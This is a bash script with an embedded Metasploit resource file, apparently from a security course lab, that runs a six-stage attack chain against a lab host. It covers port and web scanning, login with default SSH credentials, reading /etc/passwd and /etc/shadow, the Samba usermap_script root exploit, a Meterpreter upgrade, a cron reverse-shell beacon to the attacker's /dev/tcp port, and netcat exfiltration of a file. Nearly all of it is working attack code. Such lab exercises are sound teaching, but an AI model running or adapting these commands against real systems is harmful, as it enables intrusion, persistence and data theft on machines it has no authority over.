#!/bin/bash
# Kali: the six-stage custom attack. The capture itself runs on the sensor.
set -u
T=192.168.175.135
A=192.168.175.131
mkdir -p /home/kali/cne417/pcaps
sudo chown -R kali:kali /home/kali/cne417
command -v nikto >/dev/null || echo "NO_NIKTO"

echo "=== 4.1 reconnaissance: nmap -sS -sV -p- ==="
sudo nmap -sS -sV -p- -T4 -Pn $T 2>&1 | tee /tmp/p4-nmap.txt
echo "=== 4.1b web probes ==="
curl -s -m 10 -o /dev/null -w "http_root=%{http_code}\n" http://$T/
curl -s -m 10 http://$T/ | head -8
curl -s -m 10 -o /dev/null -w "phpMyAdmin=%{http_code}\n" http://$T/phpMyAdmin/
curl -s -m 10 -o /dev/null -w "dav=%{http_code}\n" http://$T/dav/

echo "=== 4.2 vulnerability scan: nikto ==="
timeout 420 nikto -h http://$T/ 2>&1 | tee /tmp/p4-nikto.txt

echo "=== 4.2b metasploit auxiliary scanners and the rest of the chain ==="
cat > /tmp/p4.rc <<'RCEOF'
spool /tmp/p4-msf.log
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
setg ExitOnSession false

echo === 4.2 auxiliary scanner smb_version ===
use auxiliary/scanner/smb/smb_version
run
echo === 4.2 auxiliary scanner ftp_version ===
use auxiliary/scanner/ftp/ftp_version
run
echo === 4.2 auxiliary scanner ssh_version ===
use auxiliary/scanner/ssh/ssh_version
run
sleep 3

echo === 4.3 initial foothold: default credentials over ssh, user level ===
use auxiliary/scanner/ssh/ssh_login
set USERNAME msfadmin
set PASSWORD msfadmin
set STOP_ON_SUCCESS true
set CreateSession true
run
sleep 8
sessions -l

echo === 4.4 local enumeration on the foothold ===
sessions -i 1 -c "id; whoami; uname -a; pwd"
sessions -i 1 -c "cat /etc/passwd | head -12; echo ---; netstat -ant 2>/dev/null | head -12"
sessions -i 1 -c "ps -eo pid,user,cmd 2>/dev/null | head -12; echo ---; ls -la /home/msfadmin | head -10"

echo === 4.4 privilege escalation: sudo rights of the foothold account ===
sessions -i 1 -c "echo msfadmin | sudo -S -l 2>&1 | tail -6"
sessions -i 1 -c "echo msfadmin | sudo -S id 2>&1 | tail -2"
sessions -i 1 -c "echo msfadmin | sudo -S cat /etc/shadow 2>&1 | head -4"

echo === 4.3b the same host through the samba usermap_script flaw, root shell ===
use exploit/multi/samba/usermap_script
set PAYLOAD cmd/unix/reverse
set RPORT 445
run
sleep 25
sessions -l

echo === 4.5 C2: upgrade the ssh shell to meterpreter ===
sessions -u 1
sleep 45
sessions -l
sessions -i 3 -c "getuid; sysinfo" 2>/dev/null || sessions -i 2 -c "getuid; sysinfo"

echo === 4.5 persistence: handler on 4445 and a cron beacon on the target ===
use exploit/multi/handler
set PAYLOAD cmd/unix/reverse_bash
set LPORT 4445
set ExitOnSession false
exploit -j
sleep 10
sessions -i 1 -c "crontab -l 2>/dev/null; (crontab -l 2>/dev/null; echo '* * * * * /bin/bash -c \"bash -i >& /dev/tcp/192.168.175.131/4445 0>&1\"') | crontab -; echo ---; crontab -l"
echo === 4.5 waiting for the beacon to reconnect by itself ===
sleep 150
sessions -l

echo === 4.6 exfiltration: dummy file written on the target ===
sessions -i 1 -c "echo CNE417_EXFIL_$(date -u +%Y%m%dT%H%M%SZ) > /tmp/cne417-exfil.txt; cat /tmp/cne417-exfil.txt; sha256sum /tmp/cne417-exfil.txt; ls -l /tmp/cne417-exfil.txt"
echo === 4.6 exfiltration over netcat to 9001 ===
sessions -i 1 -c "nc 192.168.175.131 9001 < /tmp/cne417-exfil.txt; echo exfil_rc=\$?"
sleep 12

echo === cleanup of the cron entry ===
sessions -i 1 -c "crontab -r; echo cron_removed"
echo === sessions at the end ===
sessions -l
echo === END PART 4 ===
spool off
exit
RCEOF
pkill -f 'nc -lvnp 9001' 2>/dev/null; sleep 1
rm -f /tmp/p4-9001-received.txt
nohup nc -lvnp 9001 > /tmp/p4-9001-received.txt 2>/tmp/p4-9001.err < /dev/null &
sleep 2
ss -ltn 2>/dev/null | grep -q ':9001 ' && echo BOUND_9001 || echo NOT_BOUND_9001
echo kali | sudo -S timeout 1500 msfconsole -q -r /tmp/p4.rc
echo "msf_rc=$?"
echo "=== what arrived on 9001"
cat /tmp/p4-9001-received.txt 2>/dev/null
sha256sum /tmp/p4-9001-received.txt 2>/dev/null
